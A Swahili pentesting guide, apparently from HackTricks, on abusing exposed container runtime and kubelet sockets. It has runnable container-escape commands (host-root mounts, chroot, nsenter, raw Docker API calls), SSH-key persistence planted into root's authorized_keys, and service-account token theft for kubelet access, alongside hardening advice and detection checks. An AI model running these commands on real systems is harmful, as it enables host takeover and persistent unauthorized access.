# <span class="translation-source-anchor" id="runtime-api-and-daemon-exposure"></span>Ufichuaji wa API ya Runtime na Daemon

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Muhtasari

Mashambulizi mengi halisi dhidi ya kontena hayaanzi kabisa kwa kukwepa namespace. Huanza kwa kupata ufikiaji wa mfumo mkuu wa udhibiti wa runtime. Ikiwa workload inaweza kuwasiliana na `dockerd`, `containerd`, CRI-O, Podman, au kubelet kupitia soketi ya Unix iliyowekwa ndani au kisikilizaji cha TCP kilichoachwa wazi, mshambuliaji anaweza kuomba kontena jipya lenye mapendeleo zaidi, kuweka mfumo wa faili wa hosti, kujiunga na namespaces za hosti, au kupata taarifa nyeti za nodi. Katika hali hizo, API ya runtime ndiyo mpaka halisi wa usalama, na kuidhuru ni karibu sawa na kuidhuru hosti.

Hii ndiyo sababu kufichuliwa kwa soketi ya runtime kunapaswa kurekodiwa kando na ulinzi wa kernel. Kontena lenye seccomp ya kawaida, uwezo na udhibiti wa MAC bado linaweza kuwa hatua moja tu ya API kutoka kuathiriwa kwa hosti ikiwa `/var/run/docker.sock` au `/run/containerd/containerd.sock` imewekwa ndani yake. Kutenga kontena la sasa kwa kernel kunaweza kufanya kazi sawasawa kabisa na lilivyokusudiwa, huku mfumo wa usimamizi wa runtime ukiwa umeachwa wazi kikamilifu.

## <span class="translation-source-anchor" id="daemon-access-models"></span>Miundo ya Ufikiaji wa Daemon

Docker Engine kwa kawaida hufichua API yake yenye mapendeleo kupitia soketi ya Unix ya ndani kwenye `unix:///var/run/docker.sock`. Kihistoria, pia imefichuliwa kwa mbali kupitia visikilizaji vya TCP kama `tcp://0.0.0.0:2375` au kisikilizaji kinacholindwa kwa TLS kwenye `2376`. Kuacha daemon wazi kwa ufikiaji wa mbali bila TLS thabiti na uthibitishaji wa mteja kwa hakika hugeuza API ya Docker kuwa kiolesura cha mbali cha root.

containerd, CRI-O, Podman, na kubelet hufichua maeneo mengine yenye athari kubwa yanayofanana. Majina na taratibu za kazi hutofautiana, lakini mantiki ni ileile. Ikiwa kiolesura kinamruhusu mpigaji kuunda workloads, kuweka njia za hosti, kupata vitambulisho, au kubadilisha kontena zinazoendeshwa, basi ni njia ya usimamizi yenye mapendeleo na kinapaswa kushughulikiwa ipasavyo.

Kiolesura cha wavuti cha usimamizi wa kontena kinaweza kufichua mpaka huohuo bila kutoa ufikiaji wa moja kwa moja wa akaunti ya ndani kwenye soketi. Kwa mfano, [toleo la Portainer #493](https://github.com/portainer/portainer/issues/493) lilirekodi uwezekano wa kuweka upya nenosiri la msimamizi bila uthibitishaji katika toleo la zamani la 1.11.1. Chukulia UI inayoweza kufikiwa ndani ya mfumo kama kidokezo cha kuchunguza tu: thibitisha toleo lililosakinishwa na tabia ya uthibitishaji, udhibiti halisi wa msimamizi, na iwapo endpoint inayosimamiwa nayo inaweza kuunda kontena lenye mount ya hosti inayoweza kuandikwa. [Nyaraka za Portainer](https://docs.portainer.io/admin/environments/add/docker/socket) zinaeleza kuwa usimamizi unaotegemea soketi unahitaji ufikiaji wa soketi ya Docker; endpoint isiyo ya root au iliyowekewa vizuizi hubadilisha athari kwa hosti. Usihitimishe kuwa kuna hitilafu ya uthibitishaji au ufikiaji wa root wa hosti kwa kutegemea jina la mchakato, port, au mfuatano wa toleo pekee.

Njia za kawaida za ndani zinazofaa kukaguliwa ni:

```text
/var/run/docker.sock
/run/docker.sock
/run/containerd/containerd.sock
/var/run/crio/crio.sock
/run/podman/podman.sock
/var/run/kubelet.sock
/run/buildkit/buildkitd.sock
/run/firecracker-containerd.sock
```

Mifumo ya zamani au maalumu zaidi inaweza pia kufichua endpoint kama `dockershim.sock`, `frakti.sock`, au `rktlet.sock`. Hizi si za kawaida sana katika mazingira ya kisasa, lakini zikikutana nazo zinapaswa kuchukuliwa kwa tahadhari hiyo hiyo kwa sababu zinawakilisha sehemu za udhibiti wa runtime, si soketi za kawaida za programu.

### <span class="translation-source-anchor" id="validate-equivalent-docker-api-mount-forms-at-the-management-proxy"></span>Thibitisha miundo sawia ya mount ya Docker API kwenye proksi ya usimamizi

Kiolesura cha usimamizi kinaweza kuruhusu uundaji wa kontena huku kikikataza uunganishaji wa saraka za mwenyeji. Mifuatano ya `HostConfig.Binds` na vitu vya `HostConfig.Mounts` vinaweza kuomba uunganishaji wa saraka kupitia Docker API. Wakala wa Portainer wa kuunda kontena ulikagua `Binds` lakini ukakosa maingizo ya `Mounts` yenye `Type: "bind"`. Mtumiaji aliyeingia bila haki za msimamizi, lakini mwenye ruhusa ya kuunda kontena, angeweza kutumia sehemu mbadala licha ya kizuizi cha uunganishaji wa saraka.<sup>[[3]](#references)[[4]](#references)</sup> Kipande husika cha mwili wa ombi ni:<sup>[[3]](#references)</sup>

```json
{
  "HostConfig": {
    "Mounts": [{"Type": "bind", "Source": "/host/path", "Target": "/mnt/host"}]
  }
}
```

Ikiwa wakala aliyeathiriwa anakubali ombi, daemon huunganisha chanzo kwa kutumia ruhusa zake; uunganishaji wa kusoma na kuandika unaweza kufichua faili za mwenyeji kwa kontena. Hili ni pengo katika uidhinishaji wa wakala, si ufikiaji usiohitaji uthibitishaji wa daemon ya Docker. Jaribu miundo yote miwili ya API unapokagua kizuizi cha wakala cha uunganishaji wa saraka.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="secure-remote-access"></span>Ufikiaji wa Mbali Salama

Ikiwa daemon lazima ifikiwe kutoka nje ya soketi ya ndani, muunganisho unapaswa kulindwa kwa TLS na ikiwezekana uthibitishaji wa pande zote, ili daemon ithibitishe mteja na mteja aithibitishe daemon. Desturi ya zamani ya kufungua daemon ya Docker kupitia HTTP isiyosimbwa kwa urahisi ni mojawapo ya makosa hatari zaidi katika usimamizi wa kontena, kwa sababu API ina uwezo wa kutosha kuunda kontena zenye marupurupu moja kwa moja.

Muundo wa kihistoria wa usanidi wa Docker ulionekana hivi:

```bash
DOCKER_OPTS="-H unix:///var/run/docker.sock -H tcp://192.168.56.101:2376"
sudo service docker restart
```

Kwenye mifumo ya seva pangishi inayotegemea systemd, mawasiliano ya daemon yanaweza pia kuonekana kama `fd://`, ikimaanisha kuwa mchakato hurithi soketi iliyofunguliwa awali na systemd badala ya kuifunga moja kwa moja. Somo muhimu si sintaksia halisi, bali ni matokeo ya kiusalama. Pindi daemon inaposikiliza nje ya soketi ya ndani yenye ruhusa zilizodhibitiwa kwa ukali, usalama wa usafirishaji na uthibitishaji wa mteja huwa lazima badala ya kuwa uimarishaji wa hiari.

## <span class="translation-source-anchor" id="abuse"></span>Matumizi Mabaya

Ikiwa soketi ya runtime ipo, thibitisha ni ipi, kama kuna mteja anayeendana nayo, na kama ufikiaji wa HTTP ghafi au gRPC unawezekana:

```bash
find / -maxdepth 3 \( -name docker.sock -o -name containerd.sock -o -name crio.sock -o -name podman.sock -o -name kubelet.sock \) 2>/dev/null
ss -xl | grep -E 'docker|containerd|crio|podman|kubelet' 2>/dev/null
docker -H unix:///var/run/docker.sock version 2>/dev/null
podman --url unix:///run/podman/podman.sock info 2>/dev/null
nerdctl --address /run/containerd/containerd.sock --namespace k8s.io ps 2>/dev/null
ctr --address /run/containerd/containerd.sock images ls 2>/dev/null
crictl --runtime-endpoint unix:///run/containerd/containerd.sock ps 2>/dev/null
crictl --runtime-endpoint unix:///var/run/crio/crio.sock ps 2>/dev/null
buildctl --addr unix:///run/buildkit/buildkitd.sock debug workers 2>/dev/null
```

Amri hizi ni muhimu kwa sababu zinatofautisha njia isiyofanya kazi, soketi iliyowekwa lakini isiyofikika, na API hai yenye marupurupu. Ikiwa mteja anafanikiwa, swali linalofuata ni kama API inaweza kuzindua kontena jipya lenye uunganishaji wa saraka ya mwenyeji au kushiriki nafasi za majina za mwenyeji.

### <span class="translation-source-anchor" id="when-no-client-is-installed"></span>Wakati Hakuna Mteja Aliyesakinishwa

Kutokuwepo kwa `docker`, `podman`, au CLI nyingine rafiki kwa mtumiaji hakumaanishi kuwa soketi ni salama. Docker Engine hutumia HTTP kupitia soketi yake ya Unix, na Podman hutoa API inayooana na Docker na API asilia ya Libpod kupitia `podman system service`. Hii inamaanisha kuwa mazingira madogo yenye `curl` pekee bado yanaweza kutosha kuendesha daemon:

```bash
curl --unix-socket /var/run/docker.sock http://localhost/_ping
curl --unix-socket /var/run/docker.sock http://localhost/v1.54/images/json
curl --unix-socket /var/run/docker.sock \
  -H 'Content-Type: application/json' \
  -d '{"Image":"ubuntu:24.04","Cmd":["id"],"HostConfig":{"Binds":["/:/host"]}}' \
  -X POST http://localhost/v1.54/containers/create

curl --unix-socket /run/podman/podman.sock http://d/_ping
curl --unix-socket /run/podman/podman.sock http://d/v1.40.0/images/json
```

Kwa utekelezaji wa msimbo wa PHP uliozuiwa na `open_basedir`, [miunganisho ya soketi za Unix bado ni njia tofauti](../../../network-services-pentesting/pentesting-web/php-tricks-esp/php-useful-functions-disable_functions-open_basedir-bypass/#unix-sockets-outside-open_basedir) ikiwa mchakato wa PHP una ruhusa ya mfumo wa uendeshaji ya kuunganisha.

Hili ni muhimu wakati wa uchunguzi baada ya uvamizi, kwa sababu wakati mwingine watetezi huondoa programu za kawaida za mteja lakini huacha soketi ya usimamizi ikiwa imewekwa. Kwenye seva pangishi za Podman, kumbuka kuwa njia yenye thamani kubwa hutofautiana kati ya usanidi wenye root na usio na root: `unix:///run/podman/podman.sock` kwa huduma zenye root na `unix://$XDG_RUNTIME_DIR/podman/podman.sock` kwa zile zisizo na root.

### <span class="translation-source-anchor" id="full-example-docker-socket-to-host-root"></span>Mfano Kamili: Kutoka kwenye Soketi ya Docker hadi Root ya Host

Ikiwa `docker.sock` inafikika, njia ya kawaida ya kutoroka ni kuanzisha kontena jipya linaloweka mfumo wa faili wa root wa hosti, kisha kufanya `chroot` ndani yake:

```bash
docker -H unix:///var/run/docker.sock images
docker -H unix:///var/run/docker.sock run --rm -it -v /:/host ubuntu:24.04 chroot /host /bin/bash
```

Hii hutoa utekelezaji wa moja kwa moja kama root wa hosti kupitia daemon ya Docker. Athari zake haziishii kwenye kusoma faili. Akiwa ndani ya kontena jipya, mshambuliaji anaweza kubadilisha faili za hosti, kuvuna vitambulisho vya kuingia, kupandikiza njia za kudumu za kufikia mfumo, au kuanzisha mizigo mingine ya kazi yenye haki za juu.

### <span class="translation-source-anchor" id="full-example-docker-socket-to-host-namespaces"></span>Mfano Kamili: Kutoka kwenye Soketi ya Docker hadi Nafasi za Majina za Hosti

Ikiwa mshambuliaji anapendelea kuingia kwenye nafasi za majina badala ya kufikia mfumo wa faili pekee:

```bash
docker -H unix:///var/run/docker.sock run --rm -it --pid=host --privileged ubuntu:24.04 bash
nsenter --target 1 --mount --uts --ipc --net --pid -- bash
```

Njia hii hufikia hosti kwa kuiomba runtime iunde kontena jipya lenye ufichuaji bayana wa nafasi za majina za hosti, badala ya kutumia vibaya kontena lililopo.

### <span class="translation-source-anchor" id="docker-socket-persistence-pattern"></span>Muundo wa Kudumu wa Soketi ya Docker

Udhibiti wa runtime unaweza pia kutumiwa kudumisha ufikiaji badala ya kutumia ganda mara moja tu. Muundo wa jumla ni kuunda kontena saidizi lenye mount ya hosti, kuandika nyenzo za ufikiaji zilizoidhinishwa au ndoano ya uanzishaji kwenye mfumo wa faili wa hosti uliowekwa, kisha kuthibitisha kuwa hosti inaitumia.

Muundo wa mfano:

```bash
docker -H unix:///var/run/docker.sock run -d --name helper -v /:/host ubuntu:24.04 sleep infinity
docker -H unix:///var/run/docker.sock exec helper sh -c 'mkdir -p /host/root/.ssh && chmod 700 /host/root/.ssh'
docker -H unix:///var/run/docker.sock cp ./id_ed25519.pub helper:/tmp/key.pub
docker -H unix:///var/run/docker.sock exec helper sh -c 'cat /tmp/key.pub >>/host/root/.ssh/authorized_keys'
```

Wazo hilo hilo linaweza kulenga vitengo vya systemd, vipande vya cron, faili za uanzishaji wa programu, au funguo za SSH, kulingana na kile ambacho mhusika anataka kuthibitisha. Jambo muhimu ni kwamba mabadiliko yanayodumisha ufikiaji hufanywa kupitia mamlaka ya daemon ya runtime juu ya mfumo wa faili wa hosti, si kupitia haki za ziada ndani ya kontena asilia.

### <span class="translation-source-anchor" id="raw-docker-api-helper-pivot"></span>Uhamisho kupitia Msaidizi wa API Ghafi ya Docker

CLI ya Docker inapokosekana, mtiririko huohuo wa msaidizi wenye mount ya hosti unaweza kuendeshwa kupitia HTTP kwenye soketi ya Unix. Mtiririko wa jumla ni: thibitisha API, unda kontena saidizi lenye bind mount ya hosti, lianzishe, unda mfano wa exec, kisha uanzishe exec hiyo.

```bash
curl --unix-socket /var/run/docker.sock http://localhost/_ping
curl --unix-socket /var/run/docker.sock \
  -H 'Content-Type: application/json' \
  -d '{"Image":"ubuntu:24.04","Cmd":["sleep","3600"],"HostConfig":{"Binds":["/:/host:rw"]}}' \
  -X POST http://localhost/v1.54/containers/create?name=helper
curl --unix-socket /var/run/docker.sock -X POST http://localhost/v1.54/containers/helper/start
curl --unix-socket /var/run/docker.sock \
  -H 'Content-Type: application/json' \
  -d '{"AttachStdout":true,"AttachStderr":true,"Cmd":["chroot","/host","id"]}' \
  -X POST http://localhost/v1.54/containers/helper/exec
```

Ombi la mwisho la `/exec/<id>/start` hutegemea kitambulisho cha exec kilichorejeshwa, lakini hoja ya usalama haitegemei muundo halisi wa JSON: ufikiaji ghafi wa API kwa daemon ya Docker inayoendeshwa kama root unatosha kuomba mzigo saidizi wenye uwezo mkubwa zaidi.

### <span class="translation-source-anchor" id="full-example-containerd-socket"></span>Mfano Kamili: Soketi ya containerd

Soketi ya `containerd` iliyowekwa kwa kawaida huwa hatari vilevile:<sup>[[1]](#references)</sup>

```bash
ctr --address /run/containerd/containerd.sock images pull docker.io/library/busybox:latest
ctr --address /run/containerd/containerd.sock run --tty --privileged --mount type=bind,src=/,dst=/host,options=rbind:rw docker.io/library/busybox:latest host /bin/sh
chroot /host /bin/sh
```

Ikiwa kuna kiteja kinachofanana zaidi na Docker, `nerdctl` kinaweza kuwa rahisi zaidi kuliko `ctr` kwa sababu kinafichua alama za chaguo zinazojulikana kama `--privileged`, `--pid=host`, na `-v`:

```bash
nerdctl --address /run/containerd/containerd.sock --namespace k8s.io run --rm -it \
  --privileged --pid=host -v /:/host docker.io/library/alpine:latest sh
chroot /host /bin/sh
```

Athari yake tena ni kuathiriwa kwa hosti. Hata kama zana mahususi za Docker hazipo, API nyingine ya runtime bado inaweza kutoa mamlaka sawa ya kiutawala. Kwenye nodi za Kubernetes, `crictl` pia inaweza kutosha kwa uchunguzi wa awali na mawasiliano na kontena kwa sababu huzungumza moja kwa moja na endpoint ya CRI.

### <span class="translation-source-anchor" id="buildkit-socket"></span>Soketi ya BuildKit

`buildkitd` ni rahisi kupuuzwa kwa sababu mara nyingi watu hudhani ni "sehemu tu ya nyuma ya ujenzi", lakini daemon bado ni safu ya udhibiti yenye haki za juu. Soketi ya `buildkitd.sock` inayofikika inaweza kumwezesha mshambuliaji kuendesha hatua za ujenzi kiholela, kukagua uwezo wa worker, kutumia miktadha ya ndani kutoka kwenye mazingira yaliyoathiriwa, na kuomba ruhusa hatari kama vile `network.host` au `security.insecure` ikiwa daemon imesanidiwa kuziruhusu.

Muingiliano wa kwanza unaofaa ni:

```bash
buildctl --addr unix:///run/buildkit/buildkitd.sock debug workers
buildctl --addr unix:///run/buildkit/buildkitd.sock du
```

Ikiwa daemon inakubali maombi ya ujenzi, jaribu kuona kama ruhusa zisizo salama zinapatikana:

```bash
buildctl --addr unix:///run/buildkit/buildkitd.sock build \
  --frontend dockerfile.v0 \
  --local context=. \
  --local dockerfile=. \
  --allow network.host \
  --allow security.insecure \
  --output type=local,dest=/tmp/buildkit-out
```

Athari halisi hutegemea usanidi wa daemon, lakini huduma ya BuildKit inayoendeshwa kama root yenye ruhusa zilizolegezwa si urahisishaji usio na madhara kwa wasanidi programu. Ichukulie kama sehemu nyingine ya kiutawala yenye thamani kubwa, hasa kwenye viendeshi vya CI na nodi za ujenzi zinazotumiwa kwa pamoja.

### <span class="translation-source-anchor" id="kubelet-api-over-tcp"></span>Kubelet API kupitia TCP

Kubelet si runtime ya kontena, lakini bado ni sehemu ya ndege ya usimamizi wa nodi na mara nyingi hujumuishwa katika mjadala uleule wa mipaka ya uaminifu. Ikiwa lango salama la kubelet `10250` linafikiwa kutoka kwenye mzigo wa kazi, au ikiwa vitambulisho vya nodi, kubeconfig, au haki za proksi zimefichuliwa, mshambulizi anaweza kuorodhesha Pods, kupata kumbukumbu, au kutekeleza amri katika kontena za ndani ya nodi bila kugusa kamwe njia ya udhibiti wa uandikishaji ya seva ya API ya Kubernetes.

Anza kwa ugunduzi wa haraka:

```bash
curl -sk https://127.0.0.1:10250/pods
curl -sk https://127.0.0.1:10250/runningpods/
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null)
curl -sk -H "Authorization: Bearer $TOKEN" https://127.0.0.1:10250/pods
```

Ikiwa njia ya proksi ya kubelet au seva ya API inaidhinisha `exec`, mteja anayeweza kutumia WebSocket anaweza kuitumia kutekeleza msimbo katika kontena nyingine kwenye nodi. Hii pia ndiyo sababu `nodes/proxy` yenye ruhusa ya `get` pekee ni hatari zaidi kuliko inavyoweza kuonekana: ombi bado linaweza kufikia vituo vya kubelet vinavyotekeleza amri, na mwingiliano huo wa moja kwa moja na kubelet hauonekani katika kumbukumbu za kawaida za ukaguzi za Kubernetes.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="checks"></span>Ukaguzi

Lengo la ukaguzi huu ni kubaini ikiwa kontena linaweza kufikia ndege yoyote ya usimamizi ambayo ilipaswa kubaki nje ya mpaka wa uaminifu.

```bash
mount | grep -E '/var/run|/run|docker.sock|containerd.sock|crio.sock|podman.sock|kubelet.sock'
ss -lntp 2>/dev/null | grep -E ':2375|:2376'
env | grep -E 'DOCKER_HOST|CONTAINERD_ADDRESS|CRI_CONFIG_FILE|BUILDKIT_HOST|XDG_RUNTIME_DIR'
find /run /var/run -maxdepth 3 \( -name 'buildkitd.sock' -o -name 'podman.sock' \) 2>/dev/null
```

Mambo ya kuzingatia hapa:

- Soketi ya runtime iliyopachikwa kwa kawaida ni njia ya moja kwa moja ya kupata mamlaka ya kiutawala, si ufichuaji wa taarifa tu.
- Kisiki cha TCP kwenye `2375` bila TLS kinapaswa kuchukuliwa kuwa hali ya mfumo kuathiriwa kwa mbali.
- Vigezo vya mazingira kama vile `DOCKER_HOST` mara nyingi hufichua kuwa mzigo wa kazi uliundwa kimakusudi kuwasiliana na runtime ya mwenyeji.

## <span class="translation-source-anchor" id="runtime-defaults"></span>Mipangilio Chaguomsingi ya Mazingira ya Uendeshaji

| Mazingira ya uendeshaji / mfumo | Hali chaguomsingi | Tabia chaguomsingi | Njia za kawaida za kudhoofisha mwenyewe |
| --- | --- | --- | --- |
| Docker Engine | Soketi ya Unix ya ndani kwa chaguomsingi | `dockerd` husikiliza kwenye soketi ya ndani na daemon kwa kawaida huendeshwa kwa root | kupachika `/var/run/docker.sock`, kufichua `tcp://...:2375`, TLS dhaifu au kukosekana kwake kwenye `2376` |
| Podman | CLI isiyo na daemon kwa chaguomsingi | Hakuna daemon ya upendeleo inayohitajika kwa matumizi ya kawaida ya ndani; soketi za API bado zinaweza kufichuliwa wakati `podman system service` imewashwa | kufichua `podman.sock`, kuendesha huduma kwa upana, matumizi ya API yenye root |
| containerd | Soketi ya ndani yenye upendeleo | API ya usimamizi inayofichuliwa kupitia soketi ya ndani na kwa kawaida hutumiwa na zana za kiwango cha juu | kuweka `containerd.sock` kama mount, ufikiaji mpana wa `ctr` au `nerdctl`, kufichua nafasi za majina zenye upendeleo |
| CRI-O | Soketi ya ndani yenye upendeleo | Endpoint ya CRI imekusudiwa kwa vipengele vinavyoaminika vya ndani ya nodi | kuweka `crio.sock` kama mount, kufichua endpoint ya CRI kwa workloads zisizoaminika |
| Kubelet ya Kubernetes | API ya usimamizi ya ndani ya nodi | Kubelet haipaswi kufikiwa kwa upana kutoka kwa Pods; ufikiaji unaweza kufichua hali ya pod, vitambulisho na vipengele vya utekelezaji, kutegemea authn/authz | kuweka soketi au vyeti vya kubelet kama mount, uthibitishaji dhaifu wa kubelet, mtandao wa host pamoja na endpoint ya kubelet inayofikika |



## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Unyonyaji wa soketi ya containerd, sehemu ya 1](https://thegreycorner.com/2025/02/12/containerd-socket-exploitation-part-1.html)
- [2] [Hatari za kukwepa Kubernetes API Server](https://kubernetes.io/docs/concepts/security/api-server-bypass-risks/)
- [3] [Ilani ya usalama ya Portainer - Kukwepa kizuizi cha bind-mount kupitia HostConfig.Mounts](https://github.com/portainer/portainer/security/advisories/GHSA-7fw3-x4r2-g7wc)
- [4] [Securelist - Usalama wa uboreshaji wa vifaa: Visa vya ransomware vya ESXi na Proxmox](https://securelist.com/virtualization-security-esxi-and-proxmox-ransomware-cases/121819)
